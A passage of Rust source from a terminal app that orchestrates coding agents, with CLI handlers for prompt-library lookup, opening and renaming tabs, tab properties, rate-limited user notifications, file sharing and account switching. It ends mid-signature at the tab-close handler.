fn compose_prompt(body: &str, literal: Option<&str>) -> String {
    let body = body.trim_end();
    match literal {
        Some(text) if !text.trim().is_empty() => format!("{body}\n\n{}", text.trim_start()),
        _ => body.to_string(),
    }
}

/// Resolve `prompt_ref` into the effective prompt for new/send/tab.
/// Called BEFORE any task or tab is created (fail fast: a bad selector
/// must not leave a task behind, docs/plans/cli.md Phase 4).
fn resolve_prompt_ref(
    host: &dyn CliHost,
    selector: &str,
    literal: Option<&str>,
) -> Result<String, proto::ErrorBody> {
    let prompts = fetch_prompts(host, true)
        .map_err(|e| proto::ErrorBody { code: ErrorCode::Internal, message: e, data: None })?;
    let p = resolve_prompt_selector(&prompts, selector)?;
    // Refuse an empty BODY outright, even when `-p` text would survive
    // composition: firing an empty library prompt is a mistake worth
    // naming, and silently delivering just the text (with a junk
    // leading blank line) would hide it. Alone, an empty prompt would
    // also mint a delivery id nothing ever reports on (the `-p` rule).
    if p.body.trim().is_empty() {
        return Err(proto::ErrorBody {
            code: ErrorCode::Unsupported,
            message: format!("prompt \"{}\" ({}) has an empty body", clip_title(&p.title), p.id),
            data: None,
        });
    }
    let composed = compose_prompt(&p.body, literal);
    // Mirror the CLI's PROMPT_MAX_BYTES gate: `-P` substitutes the body
    // server-side AFTER that gate ran on the literal alone, so routing
    // text through the library must not become a bypass of the limit.
    const COMPOSED_PROMPT_MAX_BYTES: usize = 900 * 1024;
    if proto::json_escaped_len(&composed) > COMPOSED_PROMPT_MAX_BYTES {
        return Err(proto::ErrorBody {
            code: ErrorCode::Unsupported,
            message: format!(
                "the composed prompt is too large (limit {} KB once encoded; control characters count sixfold)",
                COMPOSED_PROMPT_MAX_BYTES / 1024
            ),
            data: None,
        });
    }
    Ok(composed)
}

/// `termic prompts [show <sel>]`: list the library, or resolve one
/// selector and include its body. Read-only; the sandbox posture is
/// unchanged (caged agents get no CLI surface, listing included).
fn handle_prompts(req: &Request, host: &dyn CliHost) -> Reply {
    let Command::Prompts { selector } = &req.cmd else {
        unreachable!("handle_prompts called with a non-prompts command")
    };
    let id = &req.id;
    // The list form never uses bodies, so it does not fetch them.
    let prompts = match fetch_prompts(host, selector.is_some()) {
        Ok(p) => p,
        Err(e) => return Reply::err(id, ErrorCode::Internal, &e),
    };
    let entry = |p: &PromptInfo, with_body: bool| {
        // Reply lines cap at MAX_LINE_BYTES post-escape (the logs/diff
        // rule), so a pasted-a-whole-spec body is trimmed. NO marker
        // text inside the body: `show` pipes into agents, and a marker
        // would arrive as instructions. The `truncated` flag carries
        // the fact; the CLI warns on stderr.
        let (body, truncated) = if with_body {
            const BODY_BUDGET: usize = 850 * 1024;
            let (kept, cut) = proto::json_budget_prefix(&p.body, BODY_BUDGET);
            (Some(kept.to_string()), cut)
        } else {
            (None, false)
        };
        proto::PromptEntry {
            id: p.id.clone(),
            title: clip_title(&p.title),
            builtin: p.builtin,
            enabled: p.enabled,
            modified: p.modified,
            review: p.review,
            labels: p.labels.clone(),
            body,
            truncated,
        }
    };
    match selector {
        None => Reply::ok(
            id,
            ReplyData::Prompts(proto::PromptsData {
                prompts: prompts.iter().map(|p| entry(p, false)).collect(),
            }),
        ),
        Some(sel) => match resolve_prompt_selector(&prompts, sel) {
            // An empty body refuses HERE too, not just under `-P`: the
            // documented `show <sel> | send -p -` pipe would otherwise
            // print nothing, exit 0, and fail downstream with a
            // misleading stdin error. Empty prompts genuinely exist
            // (the GUI's "New prompt" persists {title:"", body:""}).
            Ok(p) if p.body.trim().is_empty() => Reply::err(
                id,
                ErrorCode::Unsupported,
                format!("prompt \"{}\" ({}) has an empty body", clip_title(&p.title), p.id),
            ),
            Ok(p) => Reply::ok(
                id,
                ReplyData::Prompts(proto::PromptsData { prompts: vec![entry(p, true)] }),
            ),
            Err(e) => Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
        },
    }
}

/// `termic tab` (GH #138). Tab creation lives in the webview (the store owns
/// the tab list and TerminalPane spawns the PTY from it), so this resolves the
/// task here and hands the rest to `new_tab`, which owns registry validation:
/// the GUI hides an unusable agent, but a CLI caller needs to be told why.
///
/// `-p` (part 2) rides the SAME delivery route `send --tab` uses: a second
/// `send_prompt` RPC targeted at the id `new_tab` just returned. Not a
/// second injection recipe; the targeted path is injectPromptTracked with
/// the spawn-pending rule, i.e. exactly what `send` to a respawned agent
/// does, so delivery stays confirmed (docs/plans/cli.md, Phase 1).
fn handle_tab(req: &Request, host: &dyn CliHost, sink: &mut dyn EventSink) -> Reply {
    let Command::Tab {
        task, project, kind, agent_args, prompt, prompt_ref, wait, timeout_ms, resume, title, cwd,
    } = &req.cmd
    else {
        unreachable!("handle_tab called with a non-tab command")
    };
    // Everything below treats "-p or -P present" as "a prompt rides
    // this tab"; the composed text is resolved right before the tab is
    // opened, after the cheap validations.
    let has_prompt = prompt.is_some() || prompt_ref.is_some();
    let id = &req.id;
    if !agent_args.is_empty() && !matches!(kind, proto::TabKind::Agent { .. }) {
        return Reply::err(id, ErrorCode::BadRequest, "tab launch arguments need an explicit --agent");
    }
    if resume.is_some() {
        // A session id only means something to a NAMED agent tab: shell /
        // terminal kinds never resume, and Default would silently bind the
        // id to whatever the task happens to run.
        let proto::TabKind::Agent { id: aid } = kind else {
            return Reply::err(id, ErrorCode::BadRequest, "resume needs an explicit --agent tab");
        };
        // Same gate as `new --resume`. An unknown/disabled agent falls
        // through: the webview owns that refusal and its message names
        // the usable ids.
        let agents = host.agents();
        if let Some(meta) = agents.iter().find(|a| a.id == *aid && a.kind == "agent") {
            if !meta.id_resume {
                let mut ids: Vec<&str> = agents
                    .iter()
                    .filter(|a| a.kind == "agent" && !a.disabled && a.id_resume)
                    .map(|a| a.id.as_str())
                    .collect();
                ids.sort();
                return Reply::err(
                    id,
                    ErrorCode::Unsupported,
                    format!(
                        "agent \"{aid}\" cannot resume a session by id (agents that can: {})",
                        ids.join(", ")
                    ),
                );
            }
        }
    }
    if let Some(p) = prompt {
        if p.trim().is_empty() && prompt_ref.is_none() {
            return Reply::err(id, ErrorCode::BadRequest, "the prompt is empty");
        }
    }
    if has_prompt {
        // A prompt needs an agent on the other end. Shell and terminal
        // kinds provably are not; Default is checked below once the task
        // is known (its cli decides), and the webview still has the
        // final word for anything we cannot prove here.
        if matches!(kind, proto::TabKind::Shell | proto::TabKind::Terminal { .. }) {
            return Reply::err(
                id,
                ErrorCode::BadRequest,
                "a prompt cannot ride a shell or terminal tab; they are write-only from the CLI",
            );
        }
    }
    if *wait && !has_prompt {
        return Reply::err(id, ErrorCode::BadRequest, "--wait needs a prompt to wait on");
    }
    // A title a selector could never reach (GH #331). Uniqueness is the
    // webview's check: it needs the live strip.
    if let Some(why) = title.as_deref().and_then(proto::tab_title_problem) {
        return Reply::err(id, ErrorCode::BadRequest, why);
    }
    let title = title.as_deref().map(str::trim).filter(|t| !t.is_empty());
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(
        &projects,
        &tasks,
        task.as_deref(),
        project.as_deref(),
        cwd.as_deref(),
    ) {
        Ok(t) => t.clone(),
        Err(e) => return Reply::err(id, e.code, &e.message),
    };
    if has_prompt && matches!(kind, proto::TabKind::Default) {
        let non_agent = t.cli == "shell"
            || t.cli == "custom"
            || host.agents().iter().any(|a| a.id == t.cli && a.kind == "terminal");
        if non_agent {
            return Reply::err(
                id,
                ErrorCode::BadRequest,
                "this task's default tab is not an agent; a prompt cannot ride it (pass --agent)",
            );
        }
    }

    // `-P` resolves BEFORE the tab is opened (fail fast: a bad selector
    // must not leave an empty tab behind, the handle_new rule).
    let prompt: Option<String> = match prompt_ref.as_deref() {
        Some(sel) => match resolve_prompt_ref(host, sel, prompt.as_deref()) {
            Ok(p) => Some(p),
            Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
        },
        None => prompt.clone(),
    };

    let (kind_str, agent_id) = match kind {
        proto::TabKind::Agent { id } => ("agent", Some(id.clone())),
        proto::TabKind::Terminal { id } => ("terminal", Some(id.clone())),
        proto::TabKind::Shell => ("shell", None),
        proto::TabKind::Default => ("default", None),
    };

    let value = match host.rpc(
        "new_tab",
        serde_json::json!({
            "taskId": t.id, "kind": kind_str, "id": agent_id, "resume": resume, "title": title,
            "agentArgs": agent_args,
        }),
        OPEN_TIMEOUT,
    ) {
        Ok(v) => v,
        // A title already in use on this task is a Conflict, the task-name
        // rule, so a script can tell it from an unusable agent id.
        Err(e) if e.starts_with(TAB_TITLE_ERR) => {
            let (code, msg) = parse_tab_title_error(&e);
            return Reply::err(id, code, msg);
        }
        // The webview owns the "which agents are usable" answer, so its
        // message is the useful one; pass it through rather than flattening
        // it into a generic failure.
        //
        // BadRequest is chosen for the DOMINANT case (a caller naming an
        // agent that is unknown, disabled, or not installed), which is a
        // genuine bad request. A transport failure here (timeout, dead
        // webview) is technically Internal and gets this code too. That is
        // deliberate, not an oversight: both map to exit_code::ERROR and the
        // message passes through either way, so the distinction is invisible
        // to callers, and Internal would mis-tag the common case.
        Err(e) => return Reply::err(id, ErrorCode::BadRequest, &e),
    };

    let tab_id = value.get("tabId").and_then(|v| v.as_str()).unwrap_or_default().to_string();
    let cli = value.get("cli").and_then(|v| v.as_str()).unwrap_or_default().to_string();
    let title = value.get("title").and_then(|v| v.as_str()).unwrap_or_default().to_string();
    if tab_id.is_empty() {
        return Reply::err(id, ErrorCode::Internal, "new_tab returned no tab id");
    }

    let Some(prompt) = prompt else {
        return Reply::ok(
            id,
            ReplyData::Tab(proto::TabData { agent_args: agent_args.clone(), task_id: t.id, tab_id, cli, title, prompt: None }),
        );
    };

    // Register delivery interest BEFORE the webview learns the id (the
    // handle_new rule): a fast report can never race past us.
    let prompt_id = uuid::Uuid::new_v4().simple().to_string();
    host.prompt_reports().expect(&prompt_id);
    let params = serde_json::json!({
        "taskId": t.id,
        "prompt": prompt,
        "promptId": prompt_id,
        "wait": wait,
        "tabId": tab_id,
        // The tab was created a moment ago and TerminalPane may still be
        // spawning its PTY: a missing PTY means wait for the spawn, not
        // a dead-target refusal.
        "spawnPending": true,
    });
    let mut sink_dead = false;
    let value = {
        let mut on_progress = |p: RpcProgress| {
            if sink_dead {
                return;
            }
            if matches!(p, RpcProgress::Idle) {
                sink_dead = sink.emit(&StreamEvent::heartbeat(id)).is_err();
            }
        };
        host.rpc_stream("send_prompt", params, SEND_TIMEOUT, &mut on_progress)
    };
    let value = match value {
        Ok(v) => v,
        Err(e) => {
            host.prompt_reports().forget(&prompt_id);
            let (code, msg) = parse_send_error(&e);
            // The tab EXISTS at this point; a reply that only said
            // "send failed" would leave the caller re-running `tab` and
            // stacking empty tabs.
            return Reply::err(
                id,
                code,
                format!("the tab was opened ({tab_id}) but the prompt failed: {msg}"),
            );
        }
    };
    let mode = value
        .get("mode")
        .and_then(|m| m.as_str())
        .unwrap_or(proto::send_mode::SPAWNED)
        .to_string();
    let capable = value.get("capable").and_then(|c| c.as_bool()).unwrap_or(true);
    if mode == proto::send_mode::QUEUED {
        let _ = sink.emit(&StreamEvent::queued(id));
    }

    if !*wait {
        // Delivered mode confirmed inside the RPC; spawned stays
        // unconfirmed by design, exactly like `send` without --wait.
        host.prompt_reports().forget(&prompt_id);
        return Reply::ok(
            id,
            ReplyData::Tab(proto::TabData {
                agent_args: agent_args.clone(),
                task_id: t.id,
                tab_id,
                cli,
                title,
                prompt: Some(proto::PromptOutcome { mode, capable, wait: None }),
            }),
        );
    }
    let deadline = timeout_ms.map(|ms| Instant::now() + Duration::from_millis(ms));
    let queued = mode == proto::send_mode::QUEUED;
    let watch = watch_agent(
        host,
        WatchOpts {
            req_id: id,
            task_id: &t.id,
            // Per-tab watch: the NEW tab's own state, so its done and
            // waiting are trustworthy (no sibling pollution).
            tab_id: Some(&tab_id),
            prompt_id: Some(&prompt_id),
            deadline,
            strict_target: false,
            queued,
            // Safe ONLY because the tab is brand new: any done it shows
            // is genuinely ours. Contrast send --tab (false: a targeted
            // PRE-EXISTING tab often wears a stale done badge from its
            // last turn). Flipping this without re-deriving that
            // difference reintroduces the stale-done bug.
            trust_done: true,
        },
        sink,
    );
    match watch {
        Ok(result) => Reply::ok(
            id,
            ReplyData::Tab(proto::TabData {
                agent_args: agent_args.clone(),
                task_id: t.id,
                tab_id,
                cli,
                title,
                prompt: Some(proto::PromptOutcome { mode, capable, wait: Some(result) }),
            }),
        ),
        Err(e) => {
            host.prompt_reports().forget(&prompt_id);
            Reply { id: id.clone(), ok: false, data: None, error: Some(e) }
        }
    }
}

// ─────────────────────────── tab close ───────────────────────────────

/// Domain failures from the `close_tab` webview handler, same sentinel
/// scheme as `parse_send_error`. The webview owns the STORE's view of the
/// strip, which can differ from the resolver's cache by a beat, so its
/// refusals need real codes rather than a flattened Internal.
fn parse_tab_close_error(e: &str) -> (ErrorCode, String) {
    let Some(rest) = e.strip_prefix("cli_tab_close:") else {
        return (ErrorCode::Internal, format!("could not close the tab ({e})"));
    };
    let (code, msg) = rest.split_once(':').unwrap_or(("", rest));
    let code = match code {
        // The store's strip no longer has it: the resolver's cache
        // trailed a tab that closed underneath us.
        "unknown_tab" => ErrorCode::NotFound,
        "task_stopped" | "not_closable" => ErrorCode::Unsupported,
        _ => ErrorCode::Internal,
    };
    (code, msg.trim().to_string())
}

/// `termic tab close`: the GUI's × as a verb (GH #185).
///
/// Ordered like `archive`, for the same reason: attached clients get the
/// in-band reason BEFORE the signal turns their stream into a bare
/// disconnect, and the PTY is gone before the webview drops the tab, so
/// the store can never hand a live pty id to a tab that no longer exists.
/// Unlike archive this is scoped to one tab, which is the entire point:
/// an orchestrator cleaning up the tabs it opened must not take down the
/// session it is driving from.
/// Sentinel prefix for the webview's typed tab-title failures (GH #331),
/// the `cli_tab_close:` scheme: `cli_tab_title:<code>: <message>`.
/// Sentinel prefix for the webview's typed tab-property failures (GH #358),
/// the `cli_tab_close:` scheme: `cli_tab_prop:<code>: <message>`.
const TAB_PROP_ERR: &str = "cli_tab_prop:";

fn parse_tab_prop_error(e: &str) -> (ErrorCode, String) {
    let Some(rest) = e.strip_prefix(TAB_PROP_ERR) else {
        return (ErrorCode::Internal, format!("could not reach the tab's properties ({e})"));
    };
    let (code, msg) = rest.split_once(':').unwrap_or(("", rest));
    let code = match code {
        "invalid" | "too_many" => ErrorCode::BadRequest,
        // The resolver's cache trailed a tab that closed underneath us.
        "unknown_tab" => ErrorCode::NotFound,
        "task_stopped" => ErrorCode::Unsupported,
        _ => ErrorCode::Internal,
    };
    (code, msg.trim().to_string())
}

/// `termic prop` (GH #358): set, clear or list the key/value properties
/// agents put on their tabs. Every read and write goes through the
/// webview's store, the one writer of `persisted_tabs`: a Rust-side write
/// would be overwritten by the next `syncDurableTabs`, and the store
/// applying one write at a time is what makes a single key atomic.
#[allow(clippy::too_many_arguments)]
fn handle_prop(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    tab: Option<&str>,
    key: Option<&str>,
    value: Option<&str>,
    cwd: Option<&str>,
) -> Reply {
    if let Some(why) = key.and_then(proto::prop_key_problem) {
        return Reply::err(id, ErrorCode::BadRequest, why);
    }
    if let Some(why) = value.and_then(proto::prop_value_problem) {
        return Reply::err(id, ErrorCode::BadRequest, why);
    }
    let setting = value.is_some();
    if setting && key.is_none() {
        return Reply::err(id, ErrorCode::BadRequest, "a value needs a key to set");
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // A write needs ONE tab; guessing the default would put an agent's
    // value on a tab it is not running in.
    let target = if setting {
        let Some(sel) = tab else {
            return Reply::err(
                id,
                ErrorCode::BadRequest,
                "which tab? pass --tab, or run this from an agent tab inside Termic ($TERMIC_TAB_ID)",
            );
        };
        match resolve_tab_selector_with(host, &t, sel, TabReach::AnyTab) {
            Ok(rt) => Some(rt.id),
            Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
        }
    } else {
        None
    };
    let mut params = serde_json::json!({ "taskId": t.id });
    if let (Some(tab_id), Some(k), Some(v)) = (&target, key, value) {
        params["set"] = serde_json::json!({ "tabId": tab_id, "key": k, "value": v.trim() });
    }
    let value = match host.rpc("tab_props", params, OPEN_TIMEOUT) {
        Ok(v) => v,
        Err(e) => {
            let (code, msg) = parse_tab_prop_error(&e);
            return Reply::err(id, code, msg);
        }
    };
    let mut tabs: Vec<proto::TabProps> = value
        .get("tabs")
        .cloned()
        .and_then(|v| serde_json::from_value(v).ok())
        .unwrap_or_default();
    let mut collected: Vec<proto::CollectedProp> = value
        .get("collected")
        .cloned()
        .and_then(|v| serde_json::from_value(v).ok())
        .unwrap_or_default();
    // `termic prop <key>` with no value reads that one key.
    if let (Some(k), false) = (key, setting) {
        collected.retain(|c| c.key == k);
        for t in &mut tabs {
            t.props.retain(|p| p.key == k);
        }
        tabs.retain(|t| !t.props.is_empty());
    }
    Reply::ok(id, ReplyData::Prop(proto::PropData { task_id: t.id, tab_id: target, tabs, collected }))
}

const TAB_TITLE_ERR: &str = "cli_tab_title:";

fn parse_tab_title_error(e: &str) -> (ErrorCode, String) {
    let Some(rest) = e.strip_prefix(TAB_TITLE_ERR) else {
        return (ErrorCode::Internal, format!("could not set the tab title ({e})"));
    };
    let (code, msg) = rest.split_once(':').unwrap_or(("", rest));
    let code = match code {
        // Another tab of the task already answers to that title.
        "conflict" => ErrorCode::Conflict,
        "invalid" => ErrorCode::BadRequest,
        // The resolver's cache trailed a tab that closed underneath us.
        "unknown_tab" => ErrorCode::NotFound,
        "task_stopped" | "not_renamable" => ErrorCode::Unsupported,
        _ => ErrorCode::Internal,
    };
    (code, msg.trim().to_string())
}

/// `termic tab --tab X --title Y` (GH #331): set or clear an open tab's
/// title, the tab strip's double-click rename as a verb. Reaches every
/// strip tab (renaming is not driving, the `tab close` reach). The
/// webview owns the uniqueness check, since only it has the live strip.
fn handle_tab_rename(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    tab: &str,
    title: &str,
    cwd: Option<&str>,
) -> Reply {
    if let Some(why) = proto::tab_title_problem(title) {
        return Reply::err(id, ErrorCode::BadRequest, why);
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let rt = match resolve_tab_selector_with(host, &t, tab, TabReach::AnyStripTab) {
        Ok(rt) => rt,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let value = match host.rpc(
        "rename_tab",
        serde_json::json!({ "taskId": t.id, "tabId": rt.id, "title": title.trim() }),
        OPEN_TIMEOUT,
    ) {
        Ok(v) => v,
        Err(e) => {
            let (code, msg) = parse_tab_title_error(&e);
            return Reply::err(id, code, msg);
        }
    };
    // The webview reports the title the tab ends up with, which after a
    // reset is the automatic one the resolver's snapshot cannot know yet.
    let title = value
        .get("title")
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .unwrap_or_else(|| title.trim().to_string());
    Reply::ok(
        id,
        ReplyData::Tab(proto::TabData { agent_args: t.persisted_tabs.iter().find(|p| p.id == rt.id).map(|p| p.agent_args.clone()).unwrap_or_default(), task_id: t.id, tab_id: rt.id, cli: rt.cli, title, prompt: None }),
    )
}

/// `mark` (GH #473): put a tab's sidebar status by hand. The webview owns
/// the badges, so this only resolves the tab and hands it over.
/// How much a task may notify: at least this far apart, and this many an hour.
const NOTIFY_GAP: Duration = Duration::from_secs(10);
const NOTIFY_PER_HOUR: usize = 20;
const NOTIFY_MAX_CHARS: usize = 500;
/// A window answers in milliseconds; one that does not is not there.
const NOTIFY_TIMEOUT: Duration = Duration::from_secs(4);

/// Why `task` may not notify now, or None (and it is counted).
fn notify_limit(sent: &mut std::collections::VecDeque<Instant>, now: Instant) -> Option<String> {
    let full = crate::cli_policy::window_full(sent, now, Duration::from_secs(3600), NOTIFY_PER_HOUR);
    if sent.back().is_some_and(|t| now.duration_since(*t) < NOTIFY_GAP) {
        return Some(format!("this task notified the user less than {} seconds ago; put it all in one message", NOTIFY_GAP.as_secs()));
    }
    if full {
        return Some(format!("this task has notified the user {NOTIFY_PER_HOUR} times in the last hour; write the rest to a scratchpad"));
    }
    sent.push_back(now);
    None
}

/// The one sentence an agent reads about what the user already hears.
fn notify_note(needs: i32, done: i32) -> String {
    let when = |s: i32| match s {
        s if s < 0 => "never".to_string(),
        0 => "at once".to_string(),
        s => format!("once this computer has gone {s}s unused"),
    };
    format!(
        "Termic already tells the user by itself: phones hear that an agent needs them (a question, a permission) {}, and that a turn ended {}. Do not notify for those; do notify, once, when you stop blocked on the user.",
        when(needs), when(done)
    )
}

#[allow(clippy::too_many_arguments)]
fn handle_notify(id: &str, host: &dyn CliHost, message: Option<&str>, asked: bool, task: Option<&str>, project: Option<&str>, cwd: Option<&str>) -> Reply {
    static SENT: std::sync::LazyLock<Mutex<HashMap<String, std::collections::VecDeque<Instant>>>> = std::sync::LazyLock::new(Default::default);
    // One line of plain text: it is drawn by the OS, on a lock screen.
    let text = message.map(|m| m.split(|c: char| c.is_control()).flat_map(str::split_whitespace).collect::<Vec<_>>().join(" "));
    if let Some(t) = &text {
        if t.is_empty() {
            return Reply::err(id, ErrorCode::BadRequest, "the message is empty");
        }
        if t.chars().count() > NOTIFY_MAX_CHARS {
            return Reply::err(id, ErrorCode::BadRequest, &format!("the message is over {NOTIFY_MAX_CHARS} characters; say it shorter, and put the rest in a scratchpad"));
        }
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => Some(t.clone()),
        // Named and not found is a mistake; not named is a caller outside any task.
        Err(e) if task.is_some() => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
        Err(_) => None,
    };
    let task_id = t.as_ref().map(|t| t.id.clone()).unwrap_or_default();
    if text.is_some() {
        if let Some(why) = notify_limit(SENT.lock().unwrap().entry(task_id.clone()).or_default(), Instant::now()) {
            return Reply::err(id, ErrorCode::BadRequest, &why);
        }
    }
    let v = match host.rpc("notify_user", serde_json::json!({ "taskId": t.as_ref().map(|t| &t.id), "message": text }), NOTIFY_TIMEOUT) {
        Ok(v) => v,
        // No window to show it in (the task's profile is closed): that is when
        // the phones matter most, so they are told all the same.
        Err(e) => {
            crate::dlog(&format!("[notify] no answer from the window, phones only: {e}"));
            let project = t.as_ref().and_then(|t| projects.iter().find(|p| p.id == t.project_id)).map(|p| p.name.as_str());
            let title = project.into_iter().chain(t.as_ref().map(|t| t.name.as_str())).collect::<Vec<_>>().join(" · ");
            serde_json::json!({ "title": if title.is_empty() { "Termic" } else { &title }, "desktop": "closed" })
        }
    };
    let get = |k: &str| v.get(k).and_then(|x| x.as_str()).unwrap_or_default().to_string();
    let idle = crate::push::idle_ms(v.get("appIdleMs").and_then(|x| x.as_u64()));
    let title = get("title");
    // Which task the call resolved to and the title phones get: a push titled
    // plain "Termic" means no task was known, and this says why.
    if text.is_some() {
        crate::dlog(&format!("[notify] asked task={} project={} resolved={} title={title:?}", task.unwrap_or("-"), project.unwrap_or("-"), if task_id.is_empty() { "-" } else { &task_id }));
    }
    let node = crate::peers::node();
    let (needs, done) = node.as_ref().map(|n| n.notify_prefs()).unwrap_or(crate::peers::NOTIFY_DEFAULTS);
    let phones = node
        .map(|n| crate::push::agent_notify(&n, text.as_deref().map(|b| (title.as_str(), b)), &task_id, asked, idle))
        .unwrap_or_default();
    Reply::ok(
        id,
        ReplyData::Notify(proto::NotifyData {
            notified: text.is_some(),
            desktop: get("desktop"),
            phones,
            idle_s: idle.map(|ms| ms / 1000),
            needs_you_after_s: needs,
            done_after_s: done,
            note: notify_note(needs, done),
        }),
    )
}

/// 30 in ten minutes: enough for a run of screenshots, not for a loop.
fn show_limit(sent: &mut std::collections::VecDeque<Instant>, now: Instant) -> Option<String> {
    while sent.front().is_some_and(|t| now.duration_since(*t) > Duration::from_secs(600)) {
        sent.pop_front();
    }
    if sent.len() >= 30 {
        return Some("30 calls in 10 minutes is the limit for one task. Send what is worth looking at, several files in one call".into());
    }
    sent.push_back(now);
    None
}

#[allow(clippy::too_many_arguments)]
fn handle_show(id: &str, host: &dyn CliHost, files: &[String], caption: Option<&str>, task: Option<&str>, project: Option<&str>, cwd: Option<&str>) -> Reply {
    static SENT: std::sync::LazyLock<Mutex<HashMap<String, std::collections::VecDeque<Instant>>>> = std::sync::LazyLock::new(Default::default);
    let bad = |m: &str| Reply::err(id, ErrorCode::BadRequest, m);
    if files.is_empty() || files.len() > crate::shown::MAX_PER_CALL {
        return bad(&format!("pass 1 to {} files", crate::shown::MAX_PER_CALL));
    }
    if caption.is_some_and(|c| c.chars().count() > crate::shown::CAPTION_CHARS) {
        return bad(&format!("the caption is over {} characters", crate::shown::CAPTION_CHARS));
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // A relative path (an MCP client sends one) is the task's own.
    let paths: Vec<PathBuf> = files.iter().map(|f| Path::new(&t.path).join(f)).collect();
    if let Some(why) = show_limit(SENT.lock().unwrap().entry(t.id.clone()).or_default(), Instant::now()) {
        return bad(&why);
    }
    let caption = caption.unwrap_or_default();
    let items = match crate::shown::add(&t.id, &paths, caption) {
        Ok(i) => i,
        Err(e) => return bad(&e),
    };
    let proj = projects.iter().find(|p| p.id == t.project_id).map(|p| p.name.as_str()).unwrap_or_default();
    let title = format!("{proj} · {}", t.name);
    let body = if caption.is_empty() { format!("Sent you {}", items.iter().map(|i| i.name.as_str()).collect::<Vec<_>>().join(", ")) } else { caption.to_string() };
    let phones = crate::peers::node()
        .map(|n| crate::push::agent_notify(&n, Some((title.as_str(), body.as_str())), &t.id, false, crate::push::idle_ms(None)))
        .unwrap_or_default();
    Reply::ok(
        id,
        ReplyData::Show(proto::ShowData {
            task_id: t.id,
            files: items.into_iter().map(|i| proto::ShownFile { id: i.id, name: i.name, size: i.size }).collect(),
            phones,
        }),
    )
}

fn handle_plan(id: &str, host: &dyn CliHost, op: &proto::PlanOp, task: Option<&str>, project: Option<&str>, cwd: Option<&str>) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let items = match crate::plans::apply(crate::plans::get(&t.id), op) {
        Ok(items) if *op == proto::PlanOp::List => Ok(items),
        Ok(items) => crate::plans::put(&t.id, items),
        Err(e) => Err(e),
    };
    match items {
        Ok(items) => Reply::ok(id, ReplyData::Plan(proto::PlanData { task_id: t.id, items })),
        Err(e) => Reply::err(id, ErrorCode::BadRequest, &e),
    }
}

fn handle_account(id: &str, host: &dyn CliHost, op: &proto::AccountOp, task: Option<&str>, project: Option<&str>, cwd: Option<&str>) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if let Some(server) = projects.iter().find(|p| p.id == t.project_id).and_then(|p| p.server.as_deref()) {
        return match crate::server_projects::task_account(server, &t.id, op) {
            Ok(d) => Reply::ok(id, ReplyData::Account(d)),
            Err(e) => Reply::err(id, ErrorCode::BadRequest, &e),
        };
    }
    let (mut data, switched) = match crate::task_account_op(&t, op) {
        Ok(v) => v,
        Err(e) => return Reply::err(id, ErrorCode::BadRequest, &e),
    };
    // The setting is written; the running agent still has the old login until
    // it restarts, which the window does (it resumes the conversation).
    if switched {
        data.restarted = host
            .rpc("account_restart", serde_json::json!({ "taskId": t.id, "agentId": data.agent }), OPEN_TIMEOUT)
            .ok()
            .and_then(|v| v.get("restarted").and_then(|r| r.as_bool()))
            .unwrap_or(false);
    }
    Reply::ok(id, ReplyData::Account(data))
}

fn handle_mark(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    tab: Option<&str>,
    state: proto::MarkState,
    cwd: Option<&str>,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // No tab named: the task's default tab, the one the row stands for.
    let default_id = || {
        let snap = host.agent_cache().snapshot();
        snap.states.get(&t.id).and_then(|e| e.tab_states.iter().find(|s| s.is_default).map(|s| s.id.clone()))
    };
    let Some(sel) = tab.map(str::to_string).or_else(default_id) else {
        return Reply::err(id, ErrorCode::BadRequest, "which tab? pass --tab; this task has no open default tab");
    };
    let rt = match resolve_tab_selector_with(host, &t, &sel, TabReach::AnyTab) {
        Ok(rt) => rt,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    if let Err(e) = host.rpc(
        "mark_tab",
        serde_json::json!({ "taskId": t.id, "tabId": rt.id, "state": state.as_str() }),
        OPEN_TIMEOUT,
    ) {
        let msg = e.strip_prefix("cli_mark:unknown_tab: ").unwrap_or(&e).to_string();
        return Reply::err(id, ErrorCode::NotFound, &msg);
    }
    Reply::ok(
        id,
        ReplyData::Tab(proto::TabData {
            agent_args: Vec::new(),
            task_id: t.id,
            tab_id: rt.id,
            cli: rt.cli,
            title: rt.title,
            prompt: None,
        }),
    )
}

fn handle_tab_close(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    tab: &str,
    yes: bool,
    cwd: Option<&str>,
